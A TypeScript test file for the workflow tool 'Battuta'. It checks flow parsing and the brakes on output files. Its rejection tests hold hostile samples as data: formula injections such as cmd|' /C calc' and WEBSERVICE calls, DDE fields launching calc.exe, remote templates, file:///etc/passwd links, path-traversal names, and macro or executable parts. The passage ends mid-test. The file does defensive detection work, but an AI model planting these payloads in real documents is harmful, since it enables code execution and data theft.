import { test, type TestContext } from 'node:test';
import assert from 'node:assert/strict';
import { chmod, mkdir, mkdtemp, readFile, readdir, realpath, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join, sep } from 'node:path';
import {
  MemoryLedger, OPEN_CEILINGS, OPEN_LIMITS, casesFromSplit, numberedName, placeTarget, checkChoice, createAiStep, datedName, fixedInputName, formulaProblem, leaveOpen,
  oleMacroProblem, openOutputsProblem, outputLimits, packageProblem, parseDefinition, pickProblem, RUNS_ON_OPEN, singleCase, xmlPartProblem, zipPartsProblem,
  type AiRequest, type FlowDefinition, type FlowInput,
} from '../src/core/flows/index.ts';
import type { ShortQuestions } from '../src/core/short-question.ts';
import { zipFiles } from '../src/system/zip-write.ts';

/**
 * «Flujos, segunda parte», A0, the open engine piece by piece: the format with `entrada`, `salida`,
 * the split and the general AI step (and the first form unchanged); the cases a split says; what the
 * person may choose; and the brakes of what leaves for the person (what runs when opened, the
 * permission to run, macros, a sheet's formulas, tops, never over a file of the person's).
 */

async function temp(t: TestContext): Promise<string> {
  const dir = await realpath(await mkdtemp(join(tmpdir(), 'battuta-open-')));
  t.after(() => rm(dir, { recursive: true, force: true }));
  return dir;
}

const FILES = new Map([['flujo.json', ''], ['repartir.py', ''], ['paso.py', ''], ['texto.md', ''], ['forma.json', '{"type":"object","properties":{"total":{"type":"number"}}}']]);
const base = (over: Record<string, unknown> = {}) => ({
  version: 1,
  entrada: { tipo: 'carpeta', explica: 'La carpeta de los partes.' },
  salida: { explica: 'Un parte por cliente.' },
  casos: { nombre: { uno: 'cliente', varios: 'clientes' } },
  pasos: [
    { id: 'repartir', tipo: 'python', ambito: 'reparto', script: 'repartir.py', explica: 'Un caso por cliente.' },
    { id: 'texto', tipo: 'ia', instrucciones: 'texto.md', esquema: 'forma.json', datos: ['caso'], explica: 'Lo resume.' },
    { id: 'paso', tipo: 'python', script: 'paso.py', explica: 'Deja el parte.' },
  ],
  resultado: { total: 'texto.total' },
  ...over,
});
const rules = (def: unknown) => {
  const r = parseDefinition(JSON.stringify(def), FILES);
  return r.ok ? [] : r.errors.map((e) => `${e.rule} ${e.at}`);
};

test('the format: entrada, salida, a split and a general AI step; a path written by the session is never what enters', () => {
  assert.deepEqual(rules(base()), []);
  // One `entrada` from before is read as one entry called «entrada»: the first form keeps working.
  assert.deepEqual((parseDefinition(JSON.stringify(base()), FILES) as { definition: FlowDefinition }).definition.entradas, [{ id: 'entrada', tipo: 'carpeta', explica: 'La carpeta de los partes.' }]);
  // What enters is the person's: no path for it in flujo.json.
  assert.ok(rules(base({ entrada: { tipo: 'carpeta', explica: 'x', ruta: '/Users/ana/Facturas' } })).some((e) => e.startsWith('schema entrada')));
  assert.ok(rules(base({ casos: { carpeta: 'facturas', patron: '*.pdf', nombre: { uno: 'a', varios: 'b' } } })).includes('input casos'), 'entrada or a folder of the project, never both');
  assert.ok(rules(base({ entrada: undefined, salida: undefined, pasos: base().pasos.slice(1) })).includes('input casos'), 'without entrada, the folder of the first form');
  // The split goes first, needs entrada, has no si.
  const [split, ai, py] = base().pasos;
  assert.ok(rules(base({ pasos: [ai, split, py] })).includes('split-step pasos.1'));
  assert.ok(rules(base({ pasos: [{ ...split, si: 'texto.total == 1' }, ai, py] })).includes('split-step pasos.0.si'));
  assert.ok(rules(base({ entrada: undefined, casos: { carpeta: 'f', patron: '*', nombre: { uno: 'a', varios: 'b' } } })).includes('split-step pasos.0'));
  // The general AI step is given something; si_vacio needs the document; its fields are of earlier steps; `caso` is reserved.
  assert.ok(rules(base({ pasos: [split, { ...ai, datos: undefined }, py] })).includes('ai-given pasos.1'));
  assert.ok(rules(base({ pasos: [split, { ...ai, si_vacio: { total: 0 } }, py] })).includes('ai-given pasos.1.si_vacio'));
  assert.ok(rules(base({ pasos: [split, { ...ai, datos: ['paso.total'] }, py] })).includes('reference pasos.1.datos.0'));
  assert.ok(rules(base({ pasos: [split, ai, { ...py, id: 'caso' }] })).includes('reserved-id pasos.2.id'));
  // A flow without entrada and a split: one case per run; entrada nada too.
  assert.deepEqual(rules(base({ entrada: { tipo: 'nada', explica: 'Nada.' }, pasos: [{ ...ai, datos: undefined, documento: true }, py] })), []);
  // Leaving the case elsewhere needs a case the person chose and a place they chose; its folder is a field of an earlier step.
  const place = { id: 'dejar', tipo: 'dejar', carpeta: 'texto.total', explica: 'Lo deja en su carpeta.' };
  assert.deepEqual(rules(base({ pasos: [split, ai, place] })), []);
  assert.ok(rules(base({ salida: undefined, pasos: [split, ai, place] })).includes('place-step pasos.2'));
  assert.ok(rules(base({ pasos: [split, ai, { ...place, carpeta: 'dejar.carpeta' }] })).includes('reference pasos.2.carpeta'));
  // `entrada/` is the step's own name in a flow with entrada: a file of the project cannot be read there.
  assert.ok(rules(base({ pasos: [split, ai, { ...py, lee: ['entrada/pedidos.csv'] }] })).includes('work-name pasos.2.lee.0'));
});

const input = (n: number): FlowInput => {
  const files = Array.from({ length: n }, (_, i) => ({ name: `d${i}.pdf`, fixed: fixedInputName(i + 1, `d${i}.PDF`), path: `/x/partes/d${i}.pdf`, key: `k${i}`, size: 1 }));
  return { kind: 'carpeta', name: 'partes', root: '/x/partes', files, entries: [{ id: 'entrada', kind: 'carpeta', name: 'partes', root: '/x/partes', files }] };
};

test('the cases a split says: by name, a file by its fixed name, keys that say whether a run already took it', () => {
  const inp = input(2);
  assert.equal(inp.files[0]!.fixed, 'entrada/f0001.pdf');
  const r = casesFromSplit({ casos: [
    { nombre: 'Fila 1', clave: 'F-1', datos: { a: 1 } },
    { nombre: 'Documento', fichero: 'entrada/f0002.pdf' },
    { nombre: 'Con datos', fichero: 'entrada/f0002.pdf', datos: { b: 2 } },
    { nombre: 'Solo datos', datos: { c: 3 } },
  ] }, inp);
  assert.ok(r.ok);
  assert.equal(r.cases[1]!.key, 'k1', 'a file alone keeps the key of the first form');
  assert.equal(r.cases[1]!.path, '/x/partes/d1.pdf');
  assert.equal(r.cases[0]!.path, null);
  assert.equal(new Set(r.cases.map((c) => c.key)).size, 4);
  const again = casesFromSplit({ casos: [{ nombre: 'Otro nombre', clave: 'F-1', datos: { a: 9 } }] }, inp);
  assert.ok(again.ok && again.cases[0]!.key === r.cases[0]!.key, 'the clave decides, not the name or the data');
  for (const bad of [{}, { casos: 'x' }, { casos: [{ nombre: '' }] }, { casos: [{ nombre: 'a', fichero: '../../etc/passwd' }] }, { casos: [{ nombre: 'a', fichero: '/x/partes/d0.pdf' }] }, { casos: [{ nombre: 'a\u0007' }] }, { casos: [{ nombre: 'a', otra: 1 }] }]) {
    assert.equal(casesFromSplit(bad, inp).ok, false, JSON.stringify(bad));
  }
  // Without a split: one case, new each run; a file that waits leaves the run with none.
  assert.notEqual(singleCase(inp, { id: 'a', date: 'd' })[0]!.key, singleCase(inp, { id: 'b', date: 'd' })[0]!.key);
  assert.deepEqual(singleCase({ kind: 'fichero', name: 'x', root: null, files: [], entries: [{ id: 'entrada', kind: 'fichero', name: 'x', root: null, files: [] }] }, { id: 'a', date: 'd' }), []);
  assert.equal(singleCase({ kind: 'nada', name: '', root: null, files: [], entries: [] }, { id: 'a', date: '2026-12-11' })[0]!.name, '2026-12-11');
});

test('what the person may choose: of the kind asked, there, never a forbidden place nor Battuta\'s own folders; nothing hidden where files land', async (t) => {
  const dir = await temp(t);
  await mkdir(join(dir, 'partes'));
  await mkdir(join(dir, '.oculta'));
  await mkdir(join(dir, 'datos-battuta', 'x'), { recursive: true });
  await mkdir(join(dir, 'prohibida'));
  await writeFile(join(dir, 'hoja.csv'), 'a\n');
  const o = { forbidden: [join(dir, 'prohibida')], deny: [join(dir, 'datos-battuta')] };
  assert.equal(await pickProblem(join(dir, 'partes'), 'carpeta', o), null);
  assert.equal(await pickProblem(join(dir, 'hoja.csv'), 'fichero', o), null);
  assert.equal(await pickProblem('partes', 'carpeta', o), 'not-absolute');
  assert.equal(await pickProblem(join(dir, 'no'), 'carpeta', o), 'missing');
  assert.equal(await pickProblem(join(dir, 'hoja.csv'), 'carpeta', o), 'not-folder');
  assert.equal(await pickProblem(join(dir, 'partes'), 'fichero', o), 'not-file');
  assert.equal(await pickProblem(join(dir, 'prohibida'), 'carpeta', o), 'forbidden');
  assert.equal(await pickProblem(join(dir, 'datos-battuta', 'x'), 'carpeta', o), 'forbidden');
  assert.equal(await pickProblem(dir, 'carpeta', o), 'forbidden', 'a folder that holds Battuta\'s data');
  assert.equal(await pickProblem(join(dir, '.oculta'), 'carpeta', o), null, 'reading a hidden folder is the person\'s choice');
  assert.equal(await pickProblem(join(dir, '.oculta'), 'carpeta', { ...o, output: true }), 'hidden');
  assert.equal(await pickProblem(join(dir, 'partes'), 'carpeta', { ...o, system: async () => true }), 'forbidden', 'a server\'s system folder');

  const def = (parseDefinition(JSON.stringify(base()), FILES) as { definition: FlowDefinition }).definition;
  assert.deepEqual(await checkChoice(def, { output: join(dir, 'partes') }, o), { ok: false, code: 'flow-input', reason: 'missing-choice' });
  // The folder it reads may be where it leaves (a folder sorted into itself): what the routine leaves never comes back as a case.
  assert.equal((await checkChoice(def, { input: join(dir, 'partes'), output: join(dir, 'partes') }, o)).ok, true);
  assert.deepEqual(await checkChoice(def, { input: join(dir, 'partes'), output: join(dir, 'partes'), move: true }, o), { ok: false, code: 'flow-output', reason: 'not-asked' }, 'moving only where the flow leaves its cases elsewhere');
  assert.deepEqual(await checkChoice(def, { input: join(dir, 'partes'), output: join(dir, 'prohibida') }, o), { ok: false, code: 'flow-output', reason: 'forbidden' });
  await mkdir(join(dir, 'salen'));
  assert.deepEqual(await checkChoice(def, { input: join(dir, 'partes'), output: join(dir, 'salen'), limits: { fileBytes: OPEN_CEILINGS.fileBytes + 1 } }, o), { ok: false, code: 'flow-limits' });
  assert.deepEqual(await checkChoice(def, { input: join(dir, 'partes'), output: join(dir, 'salen'), limits: { files: 5 } }, o), { ok: true, inputs: { entrada: { path: join(dir, 'partes') } }, input: { path: join(dir, 'partes') }, output: { path: join(dir, 'salen'), limits: { files: 5 } } });
  const placing = (parseDefinition(JSON.stringify(base({ pasos: [...base().pasos.slice(0, 2), { id: 'dejar', tipo: 'dejar', carpeta: 'texto.total', explica: 'x' }] })), FILES) as { definition: FlowDefinition }).definition;
  assert.deepEqual(await checkChoice(placing, { input: join(dir, 'partes'), output: join(dir, 'partes'), move: true }, o), { ok: true, inputs: { entrada: { path: join(dir, 'partes') } }, input: { path: join(dir, 'partes') }, output: { path: join(dir, 'partes'), move: true } });
  const nothing = (parseDefinition(JSON.stringify(base({ entrada: { tipo: 'nada', explica: 'n' }, salida: undefined, pasos: [{ id: 'texto', tipo: 'ia', instrucciones: 'texto.md', documento: true, explica: 'x' }] })), FILES) as { definition: FlowDefinition }).definition;
  assert.deepEqual(await checkChoice(nothing, { input: join(dir, 'partes') }, o), { ok: false, code: 'flow-input', reason: 'not-asked' });

  // Several things enter: each by its id, its kind, and a file by the extensions it takes.
  const many = (parseDefinition(JSON.stringify(base({
    entrada: undefined,
    entradas: [
      { id: 'facturas', tipo: 'carpeta', explica: 'Las facturas.' },
      { id: 'pedidos', tipo: 'fichero', acepta: ['.csv'], explica: 'Los pedidos.' },
    ],
    casos: { nombre: { uno: 'factura', varios: 'facturas' } },
  })), FILES) as { definition: FlowDefinition }).definition;
  await writeFile(join(dir, 'pedidos.csv'), 'pedido,proveedor\n');
  await writeFile(join(dir, 'pedidos.txt'), 'no es una hoja\n');
  assert.deepEqual(await checkChoice(many, { inputs: { facturas: join(dir, 'partes'), pedidos: join(dir, 'pedidos.txt') }, output: join(dir, 'salen') }, o), { ok: false, code: 'flow-input', reason: 'not-accepted', entry: 'pedidos' }, 'the orders file is a CSV');
  assert.deepEqual(await checkChoice(many, { inputs: { facturas: join(dir, 'partes'), pedidos: join(dir, 'pedidos.csv') }, output: join(dir, 'salen') }, o), { ok: true, inputs: { facturas: { path: join(dir, 'partes') }, pedidos: { path: join(dir, 'pedidos.csv') } }, output: { path: join(dir, 'salen') } });
});

test('the brakes of what leaves: what runs when opened, the permission to run, tops, names a disk joins; no list of formats', () => {
  const ok = (path: string, size = 10) => ({ path, kind: 'file' as const, size });
  assert.equal(openOutputsProblem([ok('informe.html'), ok('datos.parquet'), ok('raro.xyz'), ok('sin-extension'), ok('a/b/c.txt')], OPEN_LIMITS), null);
  for (const name of ['abrir.command', 'x.exe', 'x.app', 'x.bat', 'x.cmd', 'x.lnk', 'x.scpt', 'x.ps1', 'x.desktop', 'x.terminal', 'hoja.xlsm', 'doc.DOCM', 'x.vbs']) {
    assert.match(openOutputsProblem([ok(name)], OPEN_LIMITS) ?? '', /runs when it is opened/, name);
  }
  assert.match(openOutputsProblem([{ path: 'Informe.app', kind: 'folder', size: 0 }, ok('Informe.app/Contents/x.txt')], OPEN_LIMITS) ?? '', /runs when it is opened/, 'a bundle is a folder');
  assert.match(openOutputsProblem([{ ...ok('informe'), exec: true }], OPEN_LIMITS) ?? '', /permission to run/);
  assert.match(openOutputsProblem([{ path: 'l', kind: 'link', size: 0 }], OPEN_LIMITS) ?? '', /link/);
  assert.match(openOutputsProblem([ok('.oculto')], OPEN_LIMITS) ?? '', /hidden/);
  assert.match(openOutputsProblem([ok('A.txt'), ok('a.txt')], OPEN_LIMITS) ?? '', /differ only/);
  assert.match(openOutputsProblem([ok('big.bin', OPEN_LIMITS.fileBytes + 1)], OPEN_LIMITS) ?? '', /bigger than/);
  // The tops are the person's to raise, up to what a step can write at all.
  const raised = outputLimits({ fileBytes: 50 * 1024 * 1024, files: 10_000 });
  assert.equal(openOutputsProblem([ok('big.bin', OPEN_LIMITS.fileBytes + 1)], raised), null);
  assert.equal(raised.files, OPEN_CEILINGS.files);
  assert.match(openOutputsProblem([ok('a'), ok('b')], outputLimits({ files: 1 })) ?? '', /more than 1 files/);
  assert.equal(datedName('informe.md', '2026-12-10-0930'), 'informe-2026-12-10-0930.md');
  assert.equal(datedName('hoja.tar.gz', '2026-12-10-0930', 3), 'hoja.tar-2026-12-10-0930-3.gz');
  assert.equal(datedName('LEEME', '2026-12-10-0930'), 'LEEME-2026-12-10-0930');
});

test('where a case goes: a folder inside the chosen one and a plain name, whatever a step or the AI says', () => {
  assert.deepEqual(placeTarget('facturas/2026', undefined, 'escaneo 1.pdf'), { ok: true, parts: ['facturas', '2026'], name: 'escaneo 1.pdf' });
  assert.deepEqual(placeTarget('', 'Factura Sol', 'x.PDF'), { ok: true, parts: [], name: 'Factura Sol.pdf' });
  assert.deepEqual(placeTarget('/contratos/', undefined, 'c.pdf'), { ok: false, error: '«/contratos/»: a folder inside the chosen one, never a path of its own' });
  for (const [folder, name] of [['../fuera', undefined], ['a/../../b', undefined], ['.git/hooks', undefined], ['C:/Windows', undefined], ['a\\b', undefined], ['a/b/c', undefined], ['x', 'abrir.command'], ['x', '../y.pdf'], ['Informe.app', undefined], [12, undefined], ['CON', undefined]] as const) {
    assert.equal(placeTarget(folder, name, 'c.pdf').ok, false, `${String(folder)} ${String(name)}`);
  }
  assert.equal(numberedName('c.pdf', 1), 'c.pdf');
  assert.equal(numberedName('c.pdf', 3), 'c-3.pdf');
});

test('formulas: only the functions of the list, inside the workbook; documents without macros', () => {
  for (const f of [
    'HYPERLINK("http://x","y")', '_xlfn.WEBSERVICE("http://x")', 'cmd|\' /C calc\'!A0', 'IMAGE("http://x/p.png")', '[1]Hoja1!A1', "'[otro.xlsx]Hoja 1'!A1", 'SUM([1]Hoja1!A1:A9)',
    "'file:///etc/passwd'#$A1", 'CALL("kernel32","WinExec","JCJ","calc",0)', 'INDIRECT("A1")', 'CELL("filename")', 'INFO("directory")', 'GET.WORKBOOK(1)', '_xludf.MIA(1)',
    'SUM(A1)+FILTERXML(A2,"//a")', 'LAMBDA(x,x)(1)', 'IF(A1,EXEC("calc"),0)',
    // A sheet's name in single quotes with a double quote inside hides nothing after it.
    `'a"b'!A1&WEBSERVICE(B1)&'a"b'!A1`, `'a"b'!A1&EXEC("calc")&'a"b'!A1`, `'it''s "x'!A1&WEBSERVICE(B1)&"'"`, `"a'b"&WEBSERVICE(B1)&"c'd"`,
    "'C:\\docs\\[otro.xlsx]Hoja'!A1",
    // A column with a quote in its name (Excel reads it as one more character) hides nothing; nor a quoted program name.
    'Tabla1[[a"b]]&WEBSERVICE(B1)&Tabla1[[a"b]]', 'Tabla1[a"b]&EXEC("calc")&Tabla1[a"b]', 'Tabla1[[#This Row],[a"b]]&WEBSERVICE(B1)&Tabla1[[#This Row],[a"b]]',
    "Tabla1[it's]&WEBSERVICE(B1)", "'cmd'|'calc'!A1", 'Tabla1[WEBSERVICE(B1)',
  ]) assert.ok(formulaProblem(f), f);
  for (const f of [
    'SUM(A1:A9)', 'IF(B2>0,"sí","no")', 'SUM(Tabla1[Importe])', 'CONCATENATE("a|b","c")', 'VLOOKUP(A2,Hoja2!A:B,2,FALSE)', 'sum(a1:a3)', '_xlfn.XLOOKUP(A2,B:B,C:C)',
    'IFERROR(INDEX(Hoja2!B:B,MATCH(A2,Hoja2!A:A,0)),"")', 'TEXT(TODAY(),"dd/mm/yyyy")&" http://x"', 'ROUND(AVERAGE(B2:B9)*1.21,2)', 'EOMONTH(DATE(2026,12,1),0)',
    'Hoja1!$A$1:$C$9', '1+1', `SUM('Hoja de "julio"'!B2:B9)`, `'it''s'!A1&"(no) WEBSERVICE("`,
    'SUM(Tabla1[Importe (€)])', 'SUM(Tabla1[[#This Row],[Importe]])',
  ]) assert.equal(formulaProblem(f), null, f);
  assert.ok(zipPartsProblem(['[Content_Types].xml', 'word/document.xml', 'word/vbaProject.bin']));
  assert.ok(zipPartsProblem(['xl/macrosheets/sheet1.xml']));
  assert.ok(zipPartsProblem(['xl/externalLinks/externalLink1.xml']));
  assert.ok(zipPartsProblem(['Basic/Standard/Module1.xml']), 'OpenDocument macros');
  assert.equal(zipPartsProblem(['[Content_Types].xml', 'word/document.xml', 'word/media/image1.png']), null);
  const ole = Buffer.concat([Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]), Buffer.alloc(100), Buffer.from('_VBA_PROJECT', 'utf16le')]);
  assert.ok(oleMacroProblem(ole));
  assert.equal(oleMacroProblem(Buffer.concat([ole.subarray(0, 108)])), null);
});

test('what is inside an Office or OpenDocument file is read as XML: formulas however written, anything fetched from outside', () => {
  const sheet = (body: string, ns = XLSX_NS) => `<worksheet ${ns}><sheetData><row><c r="A1">${body}</c></row></sheetData></worksheet>`;
  const formulas: [string, string][] = [
    ['plain', sheet('<f>WEBSERVICE("http://x")</f>')],
    ['CDATA', sheet('<f><![CDATA[WEBSERVICE("http://x")]]></f>')],
    ['a prefix', '<x:worksheet xmlns:x="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><x:sheetData><x:row><x:c><x:f>WEBSERVICE("http://x")</x:f></x:c></x:row></x:sheetData></x:worksheet>'],
    ['another prefix for the same namespace', '<c:worksheet xmlns:c="http://purl.oclc.org/ooxml/spreadsheetml/main"><c:sheetData><c:row><c:c><c:f>WEBSERVICE("http://x")</c:f></c:c></c:row></c:sheetData></c:worksheet>'],
    ['the extension of 2009 (xm:f)', `<worksheet ${XLSX_NS} xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main"><extLst><ext><xm:f>WEBSERVICE("http://x")</xm:f></ext></extLst></worksheet>`],
    ['a numeric reference', sheet('<f>&#87;EBSERVICE("http://x")</f>')],
    ['a Calc formula in single quotes', `<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0"><table:table-cell table:formula='of:=WEBSERVICE("http://x")'/></office:document-content>`],
  ];
  for (const [how, xml] of formulas) assert.match(xmlPartProblem('xl/hojas/h1.xml', xml) ?? '', /WEBSERVICE|values only/, how);
  assert.equal(xmlPartProblem('xl/worksheets/sheet1.xml', sheet('<v>12</v>')), null, 'values are fine');
  assert.equal(xmlPartProblem('xl/worksheets/sheet1.xml', sheet('<f>SUM(A2:A9)</f><v>12</v>')), null, 'a total made by a library leaves');
  // OpenDocument carries values only: any formula, wherever it is, is refused; the same file with values leaves.
  const ods = (el: string) => `<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0" xmlns:style="urn:oasis:names:tc:opendocument:xmlns:style:1.0" xmlns:calcext="urn:org:documentfoundation:names:experimental:calc:xmlns:calcext:1.0">${el}</office:document-content>`;
  for (const [how, el] of [
    ['a SUM in a cell', `<table:table-cell table:formula='of:=SUM([.A1:.A3])'/>`],
    ['another workbook without $', `<table:table-cell table:formula="of:=['otro.ods'#Hoja1.A1]"/>`],
    ['by a network name', `<table:table-cell table:formula="of:=['//servidor/recurso/otro.ods'#Hoja1.A1]"/>`],
    ['a quoted sheet hiding a function', `<table:table-cell table:formula="of:=[$'a&quot;b'.A1]&amp;WEBSERVICE([.B1])&amp;[$'a&quot;b'.A1]"/>`],
    ['a name', `<table:named-expression table:name="x" table:expression="of:=WEBSERVICE(&quot;http://x&quot;)"/>`],
    ['a conditional format', `<calcext:condition calcext:apply-style-name="a" calcext:value="formula-is(WEBSERVICE(&quot;http://x&quot;))"/>`],
    ['a style map', `<style:map style:condition="cell-content()&gt;1" style:apply-style-name="b"/>`],
  ] as const) assert.match(xmlPartProblem('content.xml', ods(el)) ?? '', /values only/, how);
  assert.equal(xmlPartProblem('content.xml', ods('<table:table-cell office:value-type="float" office:value="12"/>')), null, 'values leave');
  assert.match(xmlPartProblem('xl/worksheets/sheet1.xml', `<?xml version="1.0" encoding="UTF-7"?>${sheet('<v>1</v>')}`) ?? '', /UTF-7/, 'another encoding');
  assert.match(xmlPartProblem('xl/workbook.xml', `<workbook ${XLSX_NS}><definedNames><definedName name="x">WEBSERVICE("http://x")</definedName></definedNames></workbook>`) ?? '', /WEBSERVICE/);
  assert.equal(xmlPartProblem('xl/workbook.xml', `<workbook ${XLSX_NS}><definedNames><definedName name="_xlnm.Print_Area">Hoja1!$A$1:$C$9</definedName></definedNames></workbook>`), null);

  const rels = (target: string, type: string, mode = ' TargetMode="External"') => `<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/${type}" Target="${target}"${mode}/></Relationships>`;
  assert.match(xmlPartProblem('word/_rels/settings.xml.rels', rels('http://ejemplo.invalid/plantilla.dotm', 'attachedTemplate')) ?? '', /from outside/, 'a remote template');
  assert.match(xmlPartProblem('word/_rels/document.xml.rels', rels('https://ejemplo.invalid/p.png', 'image')) ?? '', /from outside/, 'a linked picture');
  assert.match(xmlPartProblem('xl/_rels/workbook.xml.rels', rels('file:///C:/otro.xlsx', 'externalLinkPath', '')) ?? '', /from outside/, 'outside without saying so');
  assert.match(xmlPartProblem('word/_rels/document.xml.rels', rels('file:///etc/passwd', 'hyperlink')) ?? '', /from outside/, 'a link to a file');
  assert.equal(xmlPartProblem('word/_rels/document.xml.rels', rels('https://ejemplo.invalid/', 'hyperlink')), null, 'a link the person clicks');
  assert.equal(xmlPartProblem('word/_rels/document.xml.rels', rels('media/image1.png', 'image', '')), null);
  // Inside the package, as the usual libraries write it: from the root, or up from the part's folder.
  assert.equal(xmlPartProblem('xl/drawings/_rels/drawing1.xml.rels', rels('/xl/charts/chart1.xml', 'chart', '')), null);
  assert.equal(xmlPartProblem('xl/worksheets/_rels/sheet1.xml.rels', rels('../drawings/drawing1.xml', 'drawing', '')), null);
  assert.equal(xmlPartProblem('word/_rels/document.xml.rels', rels('../customXml/item1.xml', 'customXml', '')), null);
  assert.equal(xmlPartProblem('ppt/slides/_rels/slide1.xml.rels', rels('../slideLayouts/slideLayout1.xml', 'slideLayout', '')), null);
  assert.match(xmlPartProblem('word/_rels/document.xml.rels', rels('../../plantilla.dotm', 'attachedTemplate', '')) ?? '', /from outside/, 'above the root');
  assert.match(xmlPartProblem('_rels/.rels', rels('%2e%2e/x.xml', 'image', '')) ?? '', /from outside/, 'above the root, encoded');
  assert.match(xmlPartProblem('word/_rels/document.xml.rels', rels('//servidor/p.png', 'image', '')) ?? '', /from outside/, 'a share');
  assert.match(xmlPartProblem('word/_rels/document.xml.rels', rels('media/image1.png', 'image')) ?? '', /from outside/, 'marked external');
  // DDE by the element's name, never by «dde» anywhere in it.
  assert.equal(xmlPartProblem('word/styles.xml', '<w:styles xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:style><w:semiHidden/></w:style></w:styles>'), null);
  assert.equal(xmlPartProblem('docProps/app.xml', '<Properties><HiddenSlides>0</HiddenSlides></Properties>'), null);
  assert.match(xmlPartProblem('xl/externalLinks/x.xml', '<externalLink><ddeLink ddeService="cmd" ddeTopic="calc"/></externalLink>') ?? '', /DDE/);
  assert.match(xmlPartProblem('content.xml', '<office:document-content xmlns:office="urn:o" xmlns:table="urn:t"><table:dde-source/></office:document-content>') ?? '', /DDE/);
  const odf = (el: string) => `<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" xmlns:draw="urn:oasis:names:tc:opendocument:xmlns:drawing:1.0" xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0" xmlns:xlink="http://www.w3.org/1999/xlink">${el}</office:document-content>`;
  assert.match(xmlPartProblem('content.xml', odf('<draw:image xlink:href="http://ejemplo.invalid/p.png"/>')) ?? '', /from outside/);
  assert.equal(xmlPartProblem('content.xml', odf('<draw:image xlink:href="Pictures/p.png"/><text:a xlink:href="https://ejemplo.invalid/">web</text:a>')), null);
  const word = (body: string) => `<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>${body}</w:body></w:document>`;
  assert.match(xmlPartProblem('word/document.xml', word('<w:r><w:instrText>DDE</w:instrText></w:r><w:r><w:instrText>AUTO c:\\windows\\calc.exe</w:instrText></w:r>')) ?? '', /Word field/);
  assert.match(xmlPartProblem('word/document.xml', word('<w:fldSimple w:instr=\' INCLUDEPICTURE "http://ejemplo.invalid/p.png"\'/>')) ?? '', /Word field/);
  assert.equal(xmlPartProblem('word/document.xml', word('<w:r><w:instrText> HYPERLINK "https://ejemplo.invalid/" </w:instrText></w:r><w:p><w:r><w:t>LINK</w:t></w:r></w:p>')), null);
  // Two fields one after the other are two: «PAGE» does not hide the one behind it.
  const field = (code: string) => `<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>${code}</w:instrText></w:r><w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>1</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>`;
  assert.match(xmlPartProblem('word/document.xml', word(field('PAGE') + field('DDEAUTO c:\\windows\\calc.exe'))) ?? '', /Word field/);
  assert.match(xmlPartProblem('word/document.xml', word(field('PAGE') + field('INCLUDEPICTURE "http://ejemplo.invalid/p.png" \\d'))) ?? '', /Word field/);
  assert.match(xmlPartProblem('word/document.xml', word('<w:fldSimple w:instr="PAGE"/><w:fldSimple w:instr="INCLUDE x.doc"/>')) ?? '', /Word field/);
  assert.equal(xmlPartProblem('word/document.xml', word(field('PAGE') + field('NUMPAGES'))), null);
});

test('a sheet in another part of the zip is found by [Content_Types].xml', async () => {
  const types = '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="hoja" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/></Types>';
  const parts: Record<string, string> = { '[Content_Types].xml': types, 'xl/hojas/h1.hoja': `<worksheet ${XLSX_NS}><sheetData><row><c><f>WEBSERVICE("http://x")</f></c></row></sheetData></worksheet>`, 'xl/media/p.png': '\x89PNG' };
  assert.match(await packageProblem(Object.keys(parts), async (n) => Buffer.from(parts[n]!)) ?? '', /WEBSERVICE/);
  assert.match(await packageProblem(['[Content_Types].xml'], async () => Buffer.from('<Types><Default Extension=hoja/></Types>')) ?? '', /cannot be read/, 'a broken list of parts');
});

test('a part that is not XML by its type is looked at as what it is: a package inside with the same brakes, a program refused', async () => {
  const types = '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/><Default Extension="bin" ContentType="application/vnd.openxmlformats-officedocument.presentationml.printerSettings"/><Default Extension="xlsx" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"/></Types>';
  const inner = Buffer.from('PK\x03\x04inner');
  const pkg = (extra: Record<string, Buffer>) => ({ '[Content_Types].xml': Buffer.from(types), 'ppt/presentation.xml': Buffer.from('<p/>'), ...extra });
  const check = (parts: Record<string, Buffer>, nested?: (b: Buffer) => Promise<string | null>) => packageProblem(Object.keys(parts), async (n) => parts[n]!, nested);
  // Printer settings and a workbook inside are not read as XML.
  const seen: Buffer[] = [];
  assert.equal(await check(pkg({ 'ppt/printerSettings/printerSettings1.bin': Buffer.from([0, 1, 2, 3]), 'ppt/embeddings/Hoja.xlsx': inner }), async (b) => { seen.push(b); return null; }), null);
  assert.deepEqual(seen, [inner], 'the workbook inside is looked into as a package of its own');
  assert.match(await check(pkg({ 'ppt/embeddings/Hoja.xlsx': inner }), async () => 'a formula with WEBSERVICE') ?? '', /Hoja\.xlsx.*WEBSERVICE/);
  assert.match(await check(pkg({ 'ppt/embeddings/Hoja.xlsx': inner })) ?? '', /one inside another/, 'without a way to look into it, refused');
  // A program, a script, or an old Office object with a file packaged in it.
  assert.match(await check(pkg({ 'ppt/embeddings/x.bin': Buffer.from('MZ\x90\x00') })) ?? '', /program or a script/);
  assert.match(await check(pkg({ 'ppt/embeddings/x.bin': Buffer.from('#!/bin/sh\n') })) ?? '', /program or a script/);
